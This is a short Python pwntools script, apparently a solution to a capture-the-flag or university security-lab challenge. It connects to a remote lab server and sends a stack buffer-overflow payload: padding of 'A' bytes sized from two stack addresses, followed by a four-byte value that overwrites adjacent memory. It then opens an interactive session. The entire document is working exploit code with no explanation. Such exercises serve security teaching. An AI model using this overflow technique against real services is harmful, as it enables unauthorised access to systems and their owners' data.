from pwn import *

SERVER = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 23152

s = remote(SERVER, PORT, timeout=9999)

offset = 0xffffcf9c - 0xffffcf5c

payload = b'A' * offset + b'\x64\x63\x62\x61'

s.sendline(payload)

s.interactive()